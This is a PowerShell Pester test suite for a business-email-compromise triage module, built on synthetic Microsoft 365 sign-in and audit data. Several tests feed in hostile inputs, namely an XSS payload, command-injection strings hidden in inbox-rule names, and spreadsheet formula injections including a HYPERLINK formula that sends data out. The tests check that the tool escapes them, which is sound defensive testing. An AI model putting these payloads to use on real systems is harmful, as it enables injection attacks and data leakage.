# Pester 5 tests for BecTriage.   Run from the repo root:  Invoke-Pester ./tests
BeforeAll {
    $script:Root = Split-Path $PSScriptRoot -Parent
    Import-Module (Join-Path $script:Root 'BecTriage/BecTriage.psd1') -Force
    $script:Samples = Join-Path $script:Root 'samples'
    $script:Dana = 'dana.whitfield@harborline.example'

    function script:Invoke-Case {
        param([string[]]$Path, [hashtable]$Extra = @{})
        $out = Join-Path ([IO.Path]::GetTempPath()) ("bect-" + [guid]::NewGuid().ToString('N').Substring(0, 8))
        $null = Invoke-BecTriage -Path $Path -OutputPath $out -WarningAction SilentlyContinue @Extra
        $data = Get-Content (Join-Path $out 'findings.json') -Raw | ConvertFrom-Json
        return [pscustomobject]@{ Out = $out; Data = $data; Html = Get-Content (Join-Path $out 'report.html') -Raw -ErrorAction SilentlyContinue }
    }
    function script:Get-Rules { param($Data, $User) @($Data.findings | Where-Object { $_.user -eq $User } | ForEach-Object rule | Sort-Object -Unique) }
    function script:Get-Account { param($Data, $User) $Data.users | Where-Object { $_.user -eq $User } }
    function script:New-Tmp { $d = Join-Path ([IO.Path]::GetTempPath()) ("bect-in-" + [guid]::NewGuid().ToString('N').Substring(0, 8)); New-Item -ItemType Directory $d | Out-Null; $d }

    # builders for small synthetic cases
    function script:New-SignIn {
        param([string]$User, [string]$Time, [string]$Ip, [string]$Country = 'US', [int]$Code = 0, [int]$Asn = 7922, [string]$Device = '')
        [ordered]@{ id = [guid]::NewGuid().ToString(); createdDateTime = $Time; userPrincipalName = $User; userDisplayName = $User.Split('@')[0]; ipAddress = $Ip
            location = [ordered]@{ countryOrRegion = $Country; city = $(if ($Country -eq 'US') { 'Austin' } else { 'Lagos' })
                geoCoordinates = [ordered]@{ latitude = $(if ($Country -eq 'US') { 30.2 } else { 6.5 }); longitude = $(if ($Country -eq 'US') { -97.7 } else { 3.4 }) } }
            status = [ordered]@{ errorCode = $Code }; appDisplayName = 'Office 365 Exchange Online'; clientAppUsed = 'Browser'; isInteractive = $true
            autonomousSystemNumber = $Asn; userAgent = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0.0.0'
            deviceDetail = [ordered]@{ deviceId = $Device; operatingSystem = 'Windows 10'; browser = 'Chrome 130' } }
    }
    function script:New-Audit {
        param([string]$Operation, [string]$User, [string]$Time, [string]$Ip, [hashtable]$More = @{})
        $r = [ordered]@{ CreationTime = $Time; Id = [guid]::NewGuid().ToString(); Operation = $Operation; Workload = 'Exchange'; UserId = $User; ClientIP = $Ip; RecordType = 1 }
        foreach ($k in $More.Keys) { $r[$k] = $More[$k] }
        $r
    }
    function script:New-Params { param([System.Collections.IDictionary]$P) @(foreach ($k in $P.Keys) { [ordered]@{ Name = $k; Value = $P[$k] } }) }
    function script:Write-Case {
        param($SignIns, $Audit)
        $tmp = New-Tmp
        if ($SignIns) { ConvertTo-Json -InputObject @($SignIns) -Depth 8 | Set-Content (Join-Path $tmp 'signins.json') }
        if ($Audit) { @($Audit) | ForEach-Object { ConvertTo-Json -InputObject $_ -Depth 8 -Compress } | Set-Content (Join-Path $tmp 'ual.jsonl') }
        $tmp
    }
    function script:Get-Days { param([int]$Count) 0..($Count - 1) | ForEach-Object { ([datetime]'2026-11-02T08:00:00Z').ToUniversalTime().AddDays($_) } }
    function script:Format-T { param([datetime]$T) $T.ToString("yyyy-MM-dd'T'HH:mm:ss'Z'") }
}

Describe 'Sample scenario (Extractor-Suite layout)' {
    BeforeAll { $script:R = Invoke-Case @($script:Samples) }

    It 'writes all outputs' {
        foreach ($f in 'report.html', 'findings.json', 'findings.csv', 'timeline.csv') { Test-Path (Join-Path $script:R.Out $f) | Should -BeTrue }
    }
    It 'reaches the expected verdicts' {
        (Get-Account $script:R.Data $script:Dana).verdict | Should -Be 'Likely compromised'
        (Get-Account $script:R.Data 'svc.scanner@harborline.example').verdict | Should -Be 'Likely compromised'
        (Get-Account $script:R.Data 'marcus.reyes@harborline.example').verdict | Should -Be 'Suspicious'
        (Get-Account $script:R.Data 'ap-shared@harborline.example').verdict | Should -Be 'Suspicious'
        (Get-Account $script:R.Data 'priya.nair@harborline.example').verdict | Should -Be 'Review'
        Get-Account $script:R.Data 'jon.okafor@harborline.example' | Should -BeNullOrEmpty
    }
    It 'finds the whole attack chain on the compromised mailbox' {
        $rules = Get-Rules $script:R.Data $script:Dana
        foreach ($r in 'SI-SESSION', 'SI-RISK', 'SI-TRAVEL', 'ID-CONSENT', 'MBX-INBOX-RULE', 'MBX-SEARCH', 'ID-MFA-CHANGE', 'MBX-FORWARDING',
                       'MBX-MASS-DELETE', 'MBX-FLAGGED-IP', 'SP-ANON-LINK', 'MAIL-BURST', 'MAIL-FRAUD-RCPT', 'ID-RISKY-USER', 'EXT-ALERT') {
            $rules | Should -Contain $r
        }
    }
    It 'scores both hidden inbox rules critical and notes the one still present' {
        $rules = @($script:R.Data.findings | Where-Object { $_.rule -eq 'MBX-INBOX-RULE' -and $_.user -eq $script:Dana })
        $rules | Should -HaveCount 2
        foreach ($f in $rules) { $f.severity | Should -Be 'critical' }
        ($rules | Where-Object { $_.evidence.'rule name' -eq '..' }).evidence.'present at collection' | Should -BeTrue
    }
    It 'counts a consent seen in both the audit log and Entra audit once, and knows it was never revoked' {
        $c = @($script:R.Data.findings | Where-Object { $_.rule -eq 'ID-CONSENT' -and $_.user -eq $script:Dana })
        $c | Should -HaveCount 1
        $c[0].ip | Should -Be '192.0.2.201'
        $c[0].evidence.'still granted' | Should -BeTrue
    }
    It 'ties day-two activity to the attacker returning' {
        $fwd = $script:R.Data.findings | Where-Object { $_.rule -eq 'MBX-FORWARDING' -and $_.user -eq $script:Dana }
        ($fwd.reasons -join ' ') | Should -Match '2026-11-19 13:40'
    }
    It 'lists confirmed fraud recipients and their replies from message trace' {
        $f = $script:R.Data.findings | Where-Object { $_.rule -eq 'MAIL-FRAUD-RCPT' }
        $f.severity | Should -Be 'critical'
        @($f.evidence.'confirmed fraud messages') | Should -HaveCount 8
        @($f.evidence.replies) | Should -HaveCount 1
    }
    It 'finds a forwarding rule that only the inbox-rule snapshot shows' {
        $f = $script:R.Data.findings | Where-Object { $_.rule -eq 'MBX-INBOX-RULE' -and $_.user -eq 'ap-shared@harborline.example' }
        $f.severity | Should -Be 'critical'
        $f.evidence.source | Should -Be 'inbox rule snapshot'
    }
    It 'attributes the password spray success to the service account only' {
        (@($script:R.Data.findings | Where-Object { $_.rule -eq 'SI-SPRAY-SUCCESS' } | ForEach-Object user) -join ',') | Should -Be 'svc.scanner@harborline.example'
    }
    It 'downgrades travel on a known compliant device' {
        ($script:R.Data.findings | Where-Object { $_.rule -eq 'SI-RARE-COUNTRY' -and $_.user -eq 'priya.nair@harborline.example' }).severity | Should -Be 'low'
    }
    It 'reports posture separately and does not score it' {
        $pos = @($script:R.Data.findings | Where-Object { $_.kind -eq 'posture' } | ForEach-Object rule)
        foreach ($r in 'PST-LEGACY-AUTH', 'PST-AUDIT', 'PST-APP-MAILBOX', 'PST-NO-MFA', 'PST-CA-EXCLUSION') { $pos | Should -Contain $r }
        @($script:R.Data.findings | Where-Object { $_.kind -eq 'posture' -and $_.user }) | Should -HaveCount 0
    }
    It 'builds a response plan that starts with containment and knows what is already done' {
        $acts = (Get-Account $script:R.Data $script:Dana).actions
        $acts[0].title | Should -Be 'Contain the account'
        $acts[0].text | Should -Match 'already changed'
        ($acts | Where-Object { $_.title -eq "Remove inbox rule $([char]0x201C).$([char]0x201D)" }).text | Should -Match 'Already removed'
        ($acts.title -join ' | ') | Should -Match 'Check the mailboxes this account can open'
    }
    It 'flags privileged accounts' {
        (Get-Account $script:R.Data 'it.admin@harborline.example').privileged | Should -Contain 'Global Administrator'
    }
}

Describe 'Input formats' {
    BeforeAll {
        $script:Base = Invoke-Case @($script:Samples)
        $script:Sig = { param($d) (@($d.findings | Where-Object { $_.kind -eq 'indicator' } | ForEach-Object { "$($_.rule)|$($_.user)|$($_.severity)" }) | Sort-Object) -join "`n" }
        $script:SignInJson = Join-Path $script:Samples 'EntraID/SignInLogs/SignInLogs-interactiveUser-nonInteractiveUser-Combined.json'
        $script:UalCsv = Join-Path $script:Samples 'UnifiedAuditLog/UAL-Combined.csv'
    }
    It 'reads Purview portal UAL CSV and Graph JSON / JSONL the same way' {
        $tmp = New-Tmp
        Copy-Item -Recurse (Join-Path $script:Samples '*') $tmp
        Remove-Item (Join-Path $tmp 'UnifiedAuditLog') -Recurse
        $rows = Import-Csv $script:UalCsv
        $rows | ForEach-Object { $ad = $_.AuditData | ConvertFrom-Json
            [pscustomobject]@{ RecordId = $ad.Id; CreationDate = "$($ad.CreationTime).0000000Z"; RecordType = $_.RecordType; Operation = $_.Operations
                               UserId = $_.UserIds; AuditData = $_.AuditData; AssociatedAdminUnits = ''; AssociatedAdminUnitsNames = '' } } |
            Export-Csv (Join-Path $tmp 'purview.csv') -NoTypeInformation
        $r1 = Invoke-Case @($tmp)
        Remove-Item (Join-Path $tmp 'purview.csv')
        ($rows | ForEach-Object { $_.AuditData }) -join "`n" | Set-Content (Join-Path $tmp 'ual.jsonl')
        $r2 = Invoke-Case @($tmp)
        (& $script:Sig $r1.Data) | Should -Be (& $script:Sig $script:Base.Data)
        (& $script:Sig $r2.Data) | Should -Be (& $script:Sig $script:Base.Data)
    }
    It 'reads Entra portal CSV sign-ins' {
        $tmp = New-Tmp
        Copy-Item -Recurse (Join-Path $script:Samples '*') $tmp
        Remove-Item (Join-Path $tmp 'EntraID/SignInLogs') -Recurse
        $recs = Get-Content $script:SignInJson -Raw | ForEach-Object { $_ -replace '\]\s*\[', ',' } | ConvertFrom-Json
        $recs | ForEach-Object {
            $code = $_.status.errorCode
            [pscustomobject]@{ 'Date (UTC)' = $_.createdDateTime; 'Request ID' = $_.id; 'User agent' = $_.userAgent; 'User' = $_.userDisplayName
                'Username' = $_.userPrincipalName; 'Application' = $_.appDisplayName; 'Resource' = $_.resourceDisplayName; 'IP address' = $_.ipAddress
                'Location' = "$($_.location.city), $($_.location.state), $($_.location.countryOrRegion)"
                'Status' = $(if ($code -eq 0) { 'Success' } elseif ($code -in 50074, 50076) { 'Interrupted' } else { 'Failure' })
                'Sign-in error code' = $code; 'Failure reason' = $_.status.failureReason; 'Client app' = $_.clientAppUsed
                'Device ID' = $_.deviceDetail.deviceId; 'Browser' = $_.deviceDetail.browser; 'Operating System' = $_.deviceDetail.operatingSystem
                'Compliant' = $_.deviceDetail.isCompliant; 'Managed' = $_.deviceDetail.isManaged; 'Session ID' = $_.sessionId
                'Autonomous system  number' = $_.autonomousSystemNumber; 'Is Interactive' = $_.isInteractive }
        } | Export-Csv (Join-Path $tmp 'InteractiveSignIns_2026.csv') -NoTypeInformation
        $r = Invoke-Case @($tmp)
        (Get-Account $r.Data $script:Dana).verdict | Should -Be 'Likely compromised'
        $rules = Get-Rules $r.Data $script:Dana
        $rules | Should -Contain 'SI-TRAVEL'     # country-hop fallback: the CSV has no coordinates
        $rules | Should -Contain 'SI-SESSION'
    }
    It 'falls back to UAL logons when no sign-in export is loaded' {
        $tmp = New-Tmp
        $logon = { param($i, $ip, $ua) [ordered]@{ CreationTime = "2026-11-1$($i)T12:00:00"; Id = "l$i$ip"; RecordType = 15; Operation = 'UserLoggedIn'
            UserId = 'a@corp.example'; Workload = 'AzureActiveDirectory'; ClientIP = $ip; ErrorNumber = '0'
            ExtendedProperties = @(@{ Name = 'UserAgent'; Value = $ua }) } }
        $recs = @(0..4 | ForEach-Object { & $logon $_ '198.51.100.5' 'Mozilla/5.0' }) + @(& $logon 6 '192.0.2.66' 'python-requests/2.32')
        ConvertTo-Json -InputObject $recs -Depth 5 | Set-Content (Join-Path $tmp 'ual.json')
        $r = Invoke-Case @($tmp)
        $r.Data.meta.counts.signins | Should -Be 6
        Get-Rules $r.Data 'a@corp.example' | Should -Contain 'SI-UNUSUAL-UA'
        $r.Html | Should -Match 'rebuilt from UAL UserLoggedIn'
    }
    It 'still finds mailbox tradecraft from the audit log alone' {
        $r = Invoke-Case @($script:UalCsv)
        $rules = Get-Rules $r.Data $script:Dana
        foreach ($x in 'MBX-INBOX-RULE', 'ID-CONSENT', 'MBX-FORWARDING') { $rules | Should -Contain $x }
        $r.Html | Should -Match 'No sign-in data'
    }
    It 'de-duplicates overlapping exports' {
        $tmp = New-Tmp
        Copy-Item $script:UalCsv (Join-Path $tmp 'a.csv'); Copy-Item $script:UalCsv (Join-Path $tmp 'b.csv')
        $r = Invoke-Case @($tmp); $r0 = Invoke-Case @($script:UalCsv)
        $r.Data.meta.counts.audit | Should -Be $r0.Data.meta.counts.audit
        @($r.Data.findings) | Should -HaveCount @($r0.Data.findings).Count
    }
    It 'warns about lossy AuditData-only CSV exports' {
        $tmp = New-Tmp
        Import-Csv $script:UalCsv | Select-Object -First 50 | ForEach-Object { $_.AuditData | ConvertFrom-Json } |
            Export-Csv (Join-Path $tmp 'UAL-flat.csv') -NoTypeInformation
        $r = Invoke-Case @($tmp)
        $r.Html | Should -Match 'AuditData-only CSV'
    }
    It 'applies -Since and -Until' {
        $r = Invoke-Case @($script:Samples) @{ Since = [datetime]'2026-11-20'; Until = [datetime]'2026-11-21' }
        $events = @($r.Data.findings | Where-Object { $_.ts -and @($_.eids).Count })   # findings built from log events
        $events.Count | Should -BeGreaterThan 0
        foreach ($f in $events) {
            $day = if ($f.ts -is [datetime]) { $f.ts.ToUniversalTime().ToString('yyyy-MM-dd') } else { "$($f.ts)".Substring(0, 10) }
            $day | Should -BeIn @('2026-11-20', '2026-11-21')
        }
    }
    It 'never lets log content become markup' {
        $tmp = New-Tmp
        $hostile = '</script><img src=x onerror=alert(1)>'
        $ad = [ordered]@{ CreationTime = '2026-11-18T10:00:00'; Id = 'x1'; Operation = 'New-InboxRule'; RecordType = 1; UserId = 'victim@corp.example'
            Workload = 'Exchange'; ClientIP = '192.0.2.9:4444'
            Parameters = @(@{ Name = 'Name'; Value = $hostile }, @{ Name = 'DeleteMessage'; Value = 'True' }, @{ Name = 'SubjectContainsWords'; Value = 'invoice' }) }
        ConvertTo-Json -InputObject @($ad) -Depth 5 | Set-Content (Join-Path $tmp 'ual.json')
        $r = Invoke-Case @($tmp)
        $r.Html.Contains($hostile) | Should -BeFalse
        ([regex]::Matches($r.Html, '</script>')).Count | Should -Be 2
    }
}

Describe 'Text from the logs in commands, the report and the CSV files' {
    BeforeAll {
        $script:Curly = "x$([char]0x2019); Write-Host INJECTED; $([char]0x2018)"
        $audit = @(
            New-Audit 'New-InboxRule' 'victim@corp.example' '2026-11-18T10:00:00' '192.0.2.9' @{ Parameters = (New-Params ([ordered]@{ Name = $script:Curly; DeleteMessage = 'True'; SubjectContainsWords = 'invoice' })) }
            New-Audit 'New-InboxRule' 'victim@corp.example' '2026-11-18T10:01:00' '192.0.2.9' @{ Parameters = (New-Params ([ordered]@{ Name = '<!--<script>'; DeleteMessage = 'True'; SubjectContainsWords = 'payment' })) }
            New-Audit 'FileAccessed' '=cmd@corp.example' '2026-11-18T10:02:00' '192.0.2.9' @{ SourceFileName = '=HYPERLINK("http://x.example/?"&A1,"Open")'; Workload = 'OneDrive' }
            New-Audit 'FileAccessed' 'victim@corp.example' '2026-11-18T10:03:00' '192.0.2.9' @{ SourceFileName = '@SUM(1+1)'; Workload = 'OneDrive' }
        )
        $script:T = Invoke-Case @(Write-Case $null $audit)
    }
    It 'quotes rule names in suggested commands so they cannot add a command of their own' {
        $cmds = @((Get-Account $script:T.Data 'victim@corp.example').actions | Where-Object { $_.cmd -match 'INJECTED' })
        $cmds.Count | Should -BeGreaterThan 0
        foreach ($c in $cmds) {
            $errs = $null
            $ast = [System.Management.Automation.Language.Parser]::ParseInput($c.cmd, [ref]$null, [ref]$errs)
            @($errs).Count | Should -Be 0
            $names = @($ast.FindAll({ $args[0] -is [System.Management.Automation.Language.CommandAst] }, $true) | ForEach-Object { $_.GetCommandName() })
            $names | Should -Not -Contain 'Write-Host'
            @($names | Where-Object { $_ -notin 'Get-InboxRule', 'Where-Object', 'Format-List', 'Out-File', 'Remove-InboxRule' }) | Should -HaveCount 0
        }
    }
    It 'doubles every quote form PowerShell accepts' {
        InModuleScope BecTriage {
            foreach ($q in 0x27, 0x2018, 0x2019, 0x201A, 0x201B) {
                $value = "a$([char]$q); Stop-Process -Name x; $([char]$q)b"
                $ast = [System.Management.Automation.Language.Parser]::ParseInput("Write-Output $(ConvertTo-BtPsLiteral $value)", [ref]$null, [ref]$null)
                @($ast.FindAll({ $args[0] -is [System.Management.Automation.Language.CommandAst] }, $true)).Count | Should -Be 1
            }
        }
    }
    It 'keeps the report data block intact whatever the logs contain' {
        $script:T.Html | Should -Not -Match '<!--<script'
        ([regex]::Matches($script:T.Html, '<script')).Count | Should -Be 2
        ([regex]::Matches($script:T.Html, '</script>')).Count | Should -Be 2
        $json = [regex]::Match($script:T.Html, '(?s)<script type="application/json" id="data">(.*?)</script>').Groups[1].Value
        @(($json | ConvertFrom-Json).findings | Where-Object { $_.title -match [regex]::Escape('<!--<script>') }).Count | Should -Be 1
    }
    It 'limits the report page to its own script' {
        $csp = [regex]::Match($script:T.Html, '<meta http-equiv="Content-Security-Policy" content="([^"]+)">').Groups[1].Value
        $csp | Should -Match "default-src 'none'"
        $code = [regex]::Match($script:T.Html, '(?s)<script>(.*?)</script>').Groups[1].Value -replace "`r`n?", "`n"
        $hash = [Convert]::ToBase64String([Security.Cryptography.SHA256]::HashData([Text.Encoding]::UTF8.GetBytes($code)))
        $csp | Should -Match ([regex]::Escape("script-src 'sha256-$hash'"))
    }
    It 'writes no CSV cell that a spreadsheet would run as a formula' {
        foreach ($file in 'timeline.csv', 'findings.csv') {
            foreach ($row in (Import-Csv (Join-Path $script:T.Out $file))) {
                foreach ($p in $row.PSObject.Properties) { "$($p.Value)" | Should -Not -Match '^[=+\-@\t\r]' }
            }
        }
        @(Import-Csv (Join-Path $script:T.Out 'timeline.csv') | Where-Object { $_.detail -like "'=HYPERLINK*" }).Count | Should -Be 1
    }
}

Describe 'Ordinary activity is not mistaken for an attack' {
    It 'treats mistyped passwords behind an office address as that, not as a spray' {
        $users = 1..8 | ForEach-Object { "user$_@acme.example" }; $office = '198.51.100.10'; $si = @(); $au = @(); $day = 0
        foreach ($d in (Get-Days 10)) {
            $i = 0
            foreach ($u in $users) {
                $t = $d.AddMinutes(5 * $i)
                if ($day -eq 7 -and $i -lt 6) { $si += New-SignIn $u (Format-T $t.AddMinutes(-1)) $office -Code 50126 }
                $si += New-SignIn $u (Format-T $t) $office -Device "dev-$i"
                $au += New-Audit 'Send' $u (Format-T $t.AddMinutes(20)) $office @{ MailboxOwnerUPN = $u; Item = @{ Subject = 'Weekly status' } }
                $i++
            }
            $day++
        }
        $r = Invoke-Case @(Write-Case $si $au)
        @($r.Data.users).Count | Should -Be 0
        $spray = @($r.Data.findings | Where-Object { $_.rule -eq 'SI-SPRAY' })
        $spray | Should -HaveCount 1
        $spray[0].severity | Should -Be 'low'
        @($r.Data.findings | Where-Object { $_.rule -in 'SI-SPRAY-SUCCESS', 'MBX-FLAGGED-IP' }) | Should -HaveCount 0
    }
    It 'still calls a spray from an unfamiliar address a spray' {
        $users = 1..8 | ForEach-Object { "user$_@acme.example" }; $si = @()
        foreach ($d in (Get-Days 6)) { foreach ($u in $users) { $si += New-SignIn $u (Format-T $d) '198.51.100.10' } }
        $n = 0; foreach ($u in $users) { $si += New-SignIn $u "2026-11-05T03:0$($n):00Z" '203.0.113.40' -Code 50126 -Asn 14061; $n++ }
        $si += New-SignIn 'user3@acme.example' '2026-11-05T03:30:00Z' '203.0.113.40' -Asn 14061
        $r = Invoke-Case @(Write-Case $si $null)
        ($r.Data.findings | Where-Object { $_.rule -eq 'SI-SPRAY' }).severity | Should -Be 'high'
        ($r.Data.findings | Where-Object { $_.rule -eq 'SI-SPRAY-SUCCESS' }).user | Should -Be 'user3@acme.example'
    }
    It 'does not reach a verdict on low findings alone' {
        $u = 'pat@acme.example'
        $si = Get-Days 10 | ForEach-Object { New-SignIn $u (Format-T $_) '198.51.100.20' }
        $au = 0..4 | ForEach-Object { New-Audit 'New-InboxRule' $u "2026-11-05T09:0$($_):00" '198.51.100.20' @{ Parameters = (New-Params ([ordered]@{ Name = "Tidy $_"; MoveToFolder = 'Archive'; From = "list$_@vendor.example" })) } }
        $r = Invoke-Case @(Write-Case $si $au)
        $acct = Get-Account $r.Data $u
        $acct.verdict | Should -Be 'Review'
        $acct.score | Should -Be 15
    }
    It 'rates mailbox activity from an address with one weak indicator lower, and says why' {
        $u = 'kim@acme.example'
        $si = @(Get-Days 10 | ForEach-Object { New-SignIn $u (Format-T $_) '198.51.100.30' })
        $si += New-SignIn $u '2026-11-06T12:00:00Z' '203.0.113.90' -Asn 9009
        $au = @(New-Audit 'MailItemsAccessed' $u '2026-11-06T12:05:00' '203.0.113.90' @{ MailboxOwnerUPN = $u; OperationCount = 12 })
        $r = Invoke-Case @(Write-Case $si $au)
        $f = $r.Data.findings | Where-Object { $_.rule -eq 'MBX-FLAGGED-IP' }
        $f.severity | Should -Be 'medium'
        $f.title | Should -Match 'one weak indicator'
        (Get-Account $r.Data $u).verdict | Should -Be 'Review'
    }
    It 'treats a hosting network the account uses every day as its usual network' {
        $u = 'vpn@acme.example'; $n = 0
        $si = Get-Days 10 | ForEach-Object { $n++; New-SignIn $u (Format-T $_) "203.0.113.$n" -Asn 9009 }
        $r = Invoke-Case @(Write-Case $si $null)
        $f = @($r.Data.findings | Where-Object { $_.rule -eq 'SI-HOSTING' })
        $f | Should -HaveCount 1
        $f[0].severity | Should -Be 'low'
        $r.Data.meta.counts.flagged_ips | Should -Be 0
    }
}

Describe 'Attacks that used to slip through' {
    It 'follows an intruder who returns from a different address in the same country' {
        $u = 'lee@acme.example'
        $si = @(Get-Days 12 | ForEach-Object { New-SignIn $u (Format-T $_) '198.51.100.30' -Device 'dev-l' })
        $si += New-SignIn $u '2026-11-05T02:00:00Z' '203.0.113.5' -Country 'NG' -Asn 37282
        $si += New-SignIn $u '2026-11-09T02:00:00Z' '203.0.113.77' -Country 'NG' -Asn 37282
        $au = @(New-Audit 'MailItemsAccessed' $u '2026-11-09T02:06:00' '203.0.113.77' @{ MailboxOwnerUPN = $u; OperationCount = 40 })
        $r = Invoke-Case @(Write-Case $si $au)
        $f = $r.Data.findings | Where-Object { $_.rule -eq 'MBX-FLAGGED-IP' }
        $f.ip | Should -Be '203.0.113.77'
        $f.severity | Should -Be 'high'
        @(($r.Data.findings | Where-Object { $_.rule -eq 'SI-RARE-COUNTRY' }).evidence.addresses) | Should -Contain '203.0.113.77'
    }
    It 'does not let one outside collaborator turn their domain into a tenant domain' {
        $tmp = New-Tmp
        Copy-Item -Recurse (Join-Path $script:Samples '*') $tmp
        ConvertTo-Json -Compress -InputObject (New-Audit 'FileAccessed' 'partner@mailbox-relay.example' '2026-10-20T09:00:00' '198.51.100.99' @{ Workload = 'SharePoint'; SourceFileName = 'Q3.xlsx' }) |
            Set-Content (Join-Path $tmp 'collab.jsonl')
        $r = Invoke-Case @($tmp)
        $r.Data.meta.tenant_domains | Should -Not -Contain 'mailbox-relay.example'
        $fwd = $r.Data.findings | Where-Object { $_.rule -eq 'MBX-FORWARDING' -and $_.user -eq $script:Dana -and $_.severity -ne 'info' }
        $fwd.severity | Should -Be 'critical'
        $fwd.title | Should -Match '^External forwarding'
    }
    It 'uses the tenant domains and usage location from directory exports when they are there' {
        $tmp = New-Tmp
        Copy-Item -Recurse (Join-Path $script:Samples '*') $tmp
        'Id,IsVerified,IsDefault,IsInitial,AuthenticationType,SupportedServices', 'harborline.example,True,True,False,Managed,Email', 'harborline-group.example,True,False,False,Managed,Email', 'pending.example,False,False,False,Managed,' |
            Set-Content (Join-Path $tmp 'Domains.csv')
        $r = Invoke-Case @($tmp)
        (@($r.Data.meta.tenant_domains) -join ', ') | Should -Be 'harborline-group.example, harborline.example'
        (@($r.Data.meta.home_countries) -join ', ') | Should -Be 'US'
    }
}

Describe 'Helpers' {
    It 'parses the timestamp shapes M365 exports use' {
        InModuleScope BecTriage {
            (Format-BtIso (ConvertTo-BtUtc '2026-11-18T14:38:47')) | Should -Be '2026-11-18T14:38:47Z'
            (Format-BtIso (ConvertTo-BtUtc '2026-11-18T14:38:47.0000000Z')) | Should -Be '2026-11-18T14:38:47Z'
            (Format-BtIso (ConvertTo-BtUtc '2026-11-18T09:38:47-05:00')) | Should -Be '2026-11-18T14:38:47Z'
            (Format-BtIso (ConvertTo-BtUtc '11/18/2026 2:38:47 PM')) | Should -Be '2026-11-18T14:38:47Z'
            ConvertTo-BtUtc 'not a date' | Should -BeNullOrEmpty
        }
    }
    It 'normalises client IPs' {
        InModuleScope BecTriage {
            ConvertTo-BtIp '192.0.2.1:51515' | Should -Be '192.0.2.1'
            ConvertTo-BtIp '[2001:DB8::1]:443' | Should -Be '2001:db8::1'
            ConvertTo-BtIp '2001:db8::1' | Should -Be '2001:db8::1'
            ConvertTo-BtIp '::ffff:192.0.2.7' | Should -Be '192.0.2.7'
        }
    }
    It 'leaves ordinary inbox rules alone and scores hostile ones' {
        InModuleScope BecTriage {
            $ref = Get-BtReference
            $cfg = @{}; foreach ($k in $ref.Defaults.Keys) { $cfg[$k] = $ref.Defaults[$k] }
            $ev = [ordered]@{ Ual = @(); SignIns = @(); Directory = @(); Mail = @(); Snap = @{} }
            $A = New-BtAnalyzer -Evidence $ev -Ref $ref -Cfg $cfg -TenantDomains @('corp.example')
            (Measure-BtInboxRule $A 'Newsletters' 'Newsletters' $false $false @() '' @('news@x.example'))[0] | Should -BeNullOrEmpty
            (Measure-BtInboxRule $A 'x' '' $false $false @('evil@relay.example') 'wire' @())[0] | Should -Be 'critical'
        }
    }
    It 'reads message trace and inbox rules written as JSON lines' {
        $tmp = New-Tmp
        '{"Received":"2026-11-18T10:00:00Z","SenderAddress":"a@corp.example","RecipientAddress":"b@else.example","Subject":"=1+1","Status":"Delivered","MessageId":"<1@x>","MessageTraceId":"t1"}' | Set-Content (Join-Path $tmp 'a-MTL.jsonl')
        '{"UserName":"a@corp.example","RuleName":"..","Enabled":true,"MoveToFolder":"RSS Feeds","DeleteMessage":false,"SubjectContainsWords":"invoice","ForwardTo":""}' | Set-Content (Join-Path $tmp 'InboxRules.jsonl')
        $ev = Import-BecEvidence $tmp -WarningAction SilentlyContinue
        @($ev.MessageTrace).Count | Should -Be 1
        $ev.MessageTrace[0].subject | Should -Be '=1+1'
        @($ev.Snapshots['InboxRules']).Count | Should -Be 1
        ($ev.Inputs | Where-Object file -eq 'InboxRules.jsonl').kind | Should -Match 'Inbox rules'
    }
    It 'lists its rules' {
        @(Get-BecTriageRule).Count | Should -BeGreaterThan 30
        @(Get-BecTriageRule | Where-Object Kind -eq 'posture').Count | Should -BeGreaterThan 4
    }
}
